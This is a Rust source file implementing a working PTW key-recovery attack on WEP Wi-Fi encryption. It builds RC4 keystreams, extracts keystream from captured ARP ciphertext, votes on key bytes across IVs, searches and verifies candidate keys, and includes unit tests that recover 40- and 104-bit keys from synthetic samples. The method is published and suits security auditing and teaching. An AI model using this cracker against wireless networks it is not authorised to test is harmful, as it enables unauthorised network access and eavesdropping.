//! WEP key recovery from collected IVs (baseline `crack/wep.py`).
//!
//! [`PtwCracker`] is a native, self-contained PTW (Pyshkin-Tews-Weinmann 2007)
//! key recovery — no external aircrack. Feed it `(IV, keystream)` samples; the
//! per-IV votes are additive, so it ingests incrementally as IVs arrive and a
//! cheap search re-runs on demand.
//!
//! PTW background: a WEP per-packet RC4 key is `IV(3) || root`. The IV is
//! public, so the first 3 KSA steps are known. Klein's correlation lets each
//! packet's early keystream bytes vote for the root-key byte sums; with enough
//! IVs the correct sums win by a wide margin. Because the first ~16 plaintext
//! bytes of an ARP are fixed, ARP traffic yields the known keystream PTW
//! needs.

/// WEP key lengths to try (root-key bytes, excluding the 3-byte IV): 40-bit
/// and 104-bit. 40-bit needs only keystream[0..6]; 104-bit needs [0..14].
pub const WEP_KEYLENS: [usize; 2] = [5, 13];

/// Unique IVs at which recovery is worth attempting. 40-bit falls well under
/// this; 104-bit wants ~40-85k, so the cracker keeps trying as more arrive.
pub const CRACK_READY_THRESHOLD: usize = 10_000;

/// Known first 16 plaintext bytes of a WEP-encrypted ARP REQUEST:
/// `AA AA 03 00 00 00` LLC/SNAP, `08 06` EtherType ARP, `00 01` HW type
/// Ethernet, `08 00` proto IPv4, `06 04` address sizes, `00 01` opcode request.
/// (Broadcast ARPs relayed by the AP are requests, so byte 15 = 0x01 holds.)
pub const ARP_REQUEST_PLAINTEXT: [u8; 16] = [
    0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x08, 0x06, 0x00, 0x01, 0x08, 0x00, 0x06, 0x04, 0x00, 0x01,
];

/// First `n` bytes of the RC4 keystream for `key`.
pub fn rc4_keystream(key: &[u8], n: usize) -> Vec<u8> {
    let mut s = [0u8; 256];
    for (index, slot) in s.iter_mut().enumerate() {
        *slot = index as u8;
    }
    let mut j = 0u8;
    for i in 0..256 {
        j = j.wrapping_add(s[i]).wrapping_add(key[i % key.len()]);
        s.swap(i, j as usize);
    }
    let mut out = vec![0u8; n];
    let (mut i, mut j) = (0u8, 0u8);
    for slot in out.iter_mut() {
        i = i.wrapping_add(1);
        j = j.wrapping_add(s[i as usize]);
        s.swap(i as usize, j as usize);
        let sum = s[i as usize].wrapping_add(s[j as usize]);
        *slot = s[sum as usize];
    }
    out
}

/// Recover keystream bytes from an ARP-request ciphertext prefix via the known
/// plaintext (keystream = cipher XOR plaintext).
pub fn keystream_from_arp_cipher(cipher: &[u8]) -> Vec<u8> {
    let n = cipher.len().min(ARP_REQUEST_PLAINTEXT.len());
    (0..n).map(|index| cipher[index] ^ ARP_REQUEST_PLAINTEXT[index]).collect()
}

/// RC4 KSA state after the 3 public, IV-derived steps: the permutation S_3 and
/// the index j_3.
fn ksa_first3(iv: &[u8]) -> ([u8; 256], u8) {
    let mut s = [0u8; 256];
    for (index, slot) in s.iter_mut().enumerate() {
        *slot = index as u8;
    }
    let mut j = 0u8;
    for i in 0..3 {
        j = j.wrapping_add(s[i]).wrapping_add(iv[i]);
        s.swap(i, j as usize);
    }
    (s, j)
}

// Bounded "fudge" search (aircrack's term) caps: per byte the search tries its
// top vote-getters, exploring combinations nearest the most-voted ("argmax")
// first. The caps bound the work so a doomed attempt (too few IVs to recover
// yet) returns fast instead of grinding.
const DEPTH_CAP: u8 = 16;
const MAX_TRIALS: u32 = 100_000;

// Verify against this many held-back samples; accept the key if all but at most
// this many reproduce, tolerating the rare odd-packet-out (a frame that was
// ARP-sized + broadcast but not actually an ARP request, so its "known
// plaintext" was wrong). Without the tolerance one bad sample in the fixed
// verify set would reject the correct key forever.
const VERIFY_SAMPLES: usize = 8;
const VERIFY_TOLERANCE: usize = 1;
const VERIFY_KEEP: usize = 16;

/// Native PTW key recovery.
///
/// For each `(IV, keystream)` sample it casts one vote per root-key-sum index.
/// The sums are IV-independent (the IV contribution is subtracted), so votes
/// accumulate across all packets. [`PtwCracker::recover`] reads off the winning
/// sums, differences them into key bytes, and verifies the candidate by
/// re-deriving the keystream, trying both 40- and 104-bit lengths.
#[derive(Debug, Clone)]
pub struct PtwCracker {
    keylens: Vec<usize>,
    ready_threshold: usize,
    max_keylen: usize,
    max_trials: u32,
    /// `votes[i][v]` = #packets voting that root-sum at index `i` equals `v`.
    /// `i` runs over the key-byte indices 3 .. 2+max_keylen.
    votes: Vec<[u32; 256]>,
    count: u64,
    /// A few samples kept for candidate verification.
    verify: Vec<(Vec<u8>, Vec<u8>)>,
}

impl Default for PtwCracker {
    fn default() -> Self {
        Self::new()
    }
}

impl PtwCracker {
    pub fn new() -> Self {
        Self::with_params(WEP_KEYLENS.to_vec(), CRACK_READY_THRESHOLD)
    }

    pub fn with_params(keylens: Vec<usize>, ready_threshold: usize) -> Self {
        let max_keylen = keylens.iter().copied().max().unwrap_or(0);
        Self {
            keylens,
            ready_threshold,
            max_keylen,
            max_trials: MAX_TRIALS,
            votes: vec![[0u32; 256]; 3 + max_keylen],
            count: 0,
            verify: Vec::new(),
        }
    }

    /// Lower bound for the doomed-search test (the baseline's `_MAX_TRIALS`).
    pub fn set_max_trials(&mut self, max_trials: u32) {
        self.max_trials = max_trials;
    }

    /// Ingest one `(IV, keystream)` sample; samples too short to vote are
    /// dropped.
    pub fn feed(&mut self, iv: &[u8], keystream: &[u8]) {
        if iv.len() < 3 || keystream.len() < 2 + self.max_keylen {
            return;
        }
        let (s, j3) = ksa_first3(&iv[..3]);
        let mut s_inv = [0u8; 256];
        for x in 0..256 {
            s_inv[s[x] as usize] = x as u8;
        }
        let mut cum = j3;
        for i in 3..3 + self.max_keylen {
            cum = cum.wrapping_add(s[i]); // j3 + Σ_{l=3}^{i} S[l]
            let ks = keystream[i - 1]; // i-th keystream byte
            // Klein/PTW (approximating S_i ≈ S_3): this estimates the ROOT-key
            // sum Σ_{l=3}^{i} K[l] directly (IV-independent), so votes from
            // packets with different IVs accumulate. (Subtracting the IV sum,
            // which varies per packet, would scramble the vote.)
            let sigma = s_inv[(i as u8).wrapping_sub(ks) as usize].wrapping_sub(cum);
            self.votes[i][sigma as usize] += 1;
        }
        self.count += 1;
        if self.verify.len() < VERIFY_KEEP {
            self.verify.push((iv.to_vec(), keystream.to_vec()));
        }
    }

    /// Attempt a key from what's been fed so far; `None` while the votes do not
    /// verify for any candidate key length.
    pub fn recover(&mut self) -> Option<Vec<u8>> {
        if self.count == 0 {
            return None;
        }
        for &keylen in &self.keylens.clone() {
            // Per root-sum index, candidate σ values ranked by vote count
            // (stable: ties keep index order, like the baseline's `sorted`).
            let mut ranked: Vec<Vec<u8>> = Vec::with_capacity(keylen);
            for m in 0..keylen {
                let mut order: Vec<usize> = (0..256).collect();
                order.sort_by(|&left, &right| {
                    self.votes[3 + m][right].cmp(&self.votes[3 + m][left])
                });
                ranked.push(order.iter().map(|&value| value as u8).collect());
            }
            if let Some(key) = self.search(&ranked, keylen) {
                return Some(key);
            }
        }
        None
    }

    pub fn sample_count(&self) -> u64 {
        self.count
    }

    pub fn ready(&self) -> bool {
        self.count >= self.ready_threshold as u64
    }

    /// Turn the recovered sums back into key bytes: each sigma is a running
    /// total of the key bytes so far, so each key byte is that running total
    /// minus the previous one (the total before the first byte is 0).
    fn key_from_sigmas(sigmas: &[u8]) -> Vec<u8> {
        let mut key = vec![0u8; sigmas.len()];
        let mut prev = 0u8;
        for (m, &sigma) in sigmas.iter().enumerate() {
            key[m] = sigma.wrapping_sub(prev);
            prev = sigma;
        }
        key
    }

    /// Best-first over per-byte candidate ranks: try the all-argmax key first,
    /// then keys one rank off on one byte, etc., so a couple of not-quite-top
    /// byte sums are recovered without blowing up the search.
    fn search(&mut self, ranked: &[Vec<u8>], keylen: usize) -> Option<Vec<u8>> {
        use std::cmp::Reverse;
        use std::collections::{BinaryHeap, HashSet};

        let start = vec![0u8; keylen];
        let mut heap: BinaryHeap<Reverse<(u32, Vec<u8>)>> = BinaryHeap::new();
        heap.push(Reverse((0, start.clone())));
        let mut seen: HashSet<Vec<u8>> = HashSet::new();
        seen.insert(start);
        let mut trials = 0u32;
        while !heap.is_empty() && trials < self.max_trials {
            let Reverse((_, ranks)) = heap.pop().expect("heap non-empty");
            let sigmas: Vec<u8> =
                ranks.iter().enumerate().map(|(m, &rank)| ranked[m][rank as usize]).collect();
            trials += 1;
            let key = Self::key_from_sigmas(&sigmas);
            if self.verify_key(&key) {
                return Some(key);
            }
            for m in 0..keylen {
                if ranks[m] + 1 < DEPTH_CAP {
                    let mut next = ranks.clone();
                    next[m] += 1;
                    if seen.insert(next.clone()) {
                        let sum: u32 = next.iter().map(|&rank| u32::from(rank)).sum();
                        heap.push(Reverse((sum, next)));
                    }
                }
            }
        }
        None
    }

    /// Re-derive each held-back sample's keystream with this key and count
    /// matches; a wrong key matches ~none, the right key matches all (bar an
    /// odd packet). Drops any confirmed odd-packet-out from the verify set.
    fn verify_key(&mut self, key: &[u8]) -> bool {
        if self.verify.is_empty() {
            return false;
        }
        let checks = self.verify.len().min(VERIFY_SAMPLES);
        let need = 2 + key.len();
        let mut mismatches = Vec::new();
        for (idx, (iv, ks)) in self.verify.iter().take(checks).enumerate() {
            // The baseline keys RC4 with the full stored IV + key.
            let rc4_key: Vec<u8> = iv.iter().copied().chain(key.iter().copied()).collect();
            let produced = rc4_keystream(&rc4_key, need);
            if produced.iter().zip(ks.iter()).any(|(a, b)| a != b) {
                mismatches.push(idx);
                // Bail the instant a wrong key exceeds tolerance: this keeps the
                // per-candidate cost ~2 RC4 across the brute-force search
                // instead of always paying for all VERIFY_SAMPLES.
                if mismatches.len() > VERIFY_TOLERANCE {
                    return false;
                }
            }
        }
        // Correct key (modulo a stray sample): evict the odd ones so they can't
        // poison a future check.
        for idx in mismatches.into_iter().rev() {
            self.verify.remove(idx);
        }
        true
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rc4_known_answer() {
        // Classic test vector: RC4("Key") ⊕ "Plaintext" = BBF316E8D940AF0AD3.
        let ks = rc4_keystream(b"Key", b"Plaintext".len());
        let ct: Vec<u8> = ks.iter().zip(b"Plaintext").map(|(a, b)| a ^ b).collect();
        assert_eq!(
            ct.iter().map(|byte| format!("{byte:02X}")).collect::<String>(),
            "BBF316E8D940AF0AD3"
        );
    }

    #[test]
    fn keystream_from_arp_cipher_roundtrips() {
        let ks: Vec<u8> = (0..16u8).collect();
        let cipher: Vec<u8> = ks.iter().zip(ARP_REQUEST_PLAINTEXT).map(|(a, b)| a ^ b).collect();
        assert_eq!(keystream_from_arp_cipher(&cipher), ks);
    }

    /// n synthetic WEP ARP packets under `key`: a fixed IV sequence + the
    /// keystream a cracker would derive from the known ARP plaintext. (The
    /// baseline uses `random.Random(seed)`; a fixed LCG keeps this dependency-
    /// free and the recovery is seed-insensitive.)
    fn synth_samples(key: &[u8], n: usize, seed: u32) -> Vec<(Vec<u8>, Vec<u8>)> {
        let mut state = seed | 1;
        let mut out = Vec::with_capacity(n);
        for _ in 0..n {
            let mut iv = Vec::with_capacity(3);
            for _ in 0..3 {
                state = state.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
                iv.push((state >> 16) as u8);
            }
            let ks = rc4_keystream(&[iv.as_slice(), key].concat(), 16);
            out.push((iv, ks));
        }
        out
    }

    #[test]
    fn ptw_recovers_40bit_key() {
        let key = hex_bytes("6162636465"); // "abcde", the user's dd-wrt test key
        let mut cracker = PtwCracker::new();
        for (iv, ks) in synth_samples(&key, 40_000, 1) {
            cracker.feed(&iv, &ks);
        }
        assert_eq!(cracker.recover(), Some(key));
    }

    #[test]
    fn ptw_recovers_random_40bit_key() {
        // A fixed varied key so the test can't flake (the baseline draws one
        // from random.Random(11); any non-trivial key exercises the same path).
        let key = hex_bytes("f0f1f2f3f4");
        let mut cracker = PtwCracker::new();
        for (iv, ks) in synth_samples(&key, 60_000, 7) {
            cracker.feed(&iv, &ks);
        }
        assert_eq!(cracker.recover(), Some(key));
    }

    #[test]
    fn ptw_clone_roundtrip_recovers_after_copy() {
        // The baseline pickles the cracker into a ProcessPoolExecutor worker;
        // the Rust equivalent of that round-trip is Clone.
        let key = hex_bytes("6162636465");
        let mut cracker = PtwCracker::new();
        for (iv, ks) in synth_samples(&key, 40_000, 1) {
            cracker.feed(&iv, &ks);
        }
        let mut copy = cracker.clone();
        assert_eq!(copy.recover(), Some(key));
    }

    #[test]
    fn ptw_recovers_104bit_key() {
        let key: Vec<u8> =
            synth_samples(b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d", 13, 99)
                .iter()
                .map(|(_, ks)| ks[0].wrapping_add(0x40))
                .collect();
        let mut cracker = PtwCracker::new();
        for (iv, ks) in synth_samples(&key, 90_000, 3) {
            cracker.feed(&iv, &ks);
        }
        assert_eq!(cracker.recover(), Some(key));
    }

    #[test]
    fn ptw_tolerates_one_odd_packet_in_verify() {
        let key = hex_bytes("6162636465");
        let mut cracker = PtwCracker::new();
        for (iv, ks) in synth_samples(&key, 40_000, 1) {
            cracker.feed(&iv, &ks);
        }
        // Poison one verify sample (an ARP-sized broadcast that wasn't actually
        // an ARP → wrong "known plaintext").
        let poisoned: Vec<u8> = cracker.verify[0].1.iter().map(|byte| byte ^ 0xff).collect();
        cracker.verify[0].1 = poisoned;
        assert_eq!(cracker.recover(), Some(key));
    }

    #[test]
    fn ptw_no_false_key_with_few_samples() {
        let key = hex_bytes("13579bdf24");
        let mut cracker = PtwCracker::new();
        cracker.set_max_trials(2_000); // bound the doomed search
        for (iv, ks) in synth_samples(&key, 50, 5) {
            cracker.feed(&iv, &ks);
        }
        // Far too few IVs: must not return a bogus key (verification guards it).
        assert_eq!(cracker.recover(), None);
    }

    #[test]
    fn feed_drops_short_samples_and_tracks_readiness() {
        let mut cracker = PtwCracker::with_params(vec![5], 4);
        cracker.feed(&[0x01, 0x02], &[0u8; 16]); // short IV: dropped
        assert_eq!(cracker.sample_count(), 0);
        let (_, ks) = synth_samples(b"abcde", 1, 1)[0].clone();
        cracker.feed(&[0x01, 0x02, 0x03], &ks);
        cracker.feed(&[0x04, 0x05, 0x06], &ks);
        assert_eq!(cracker.sample_count(), 2);
        assert!(!cracker.ready());
        cracker.feed(&[0x07, 0x08, 0x09], &ks);
        cracker.feed(&[0x0a, 0x0b, 0x0c], &ks);
        assert!(cracker.ready());
    }

    fn hex_bytes(value: &str) -> Vec<u8> {
        (0..value.len() / 2)
            .map(|index| u8::from_str_radix(&value[2 * index..2 * index + 2], 16).expect("hex"))
            .collect()
    }
}
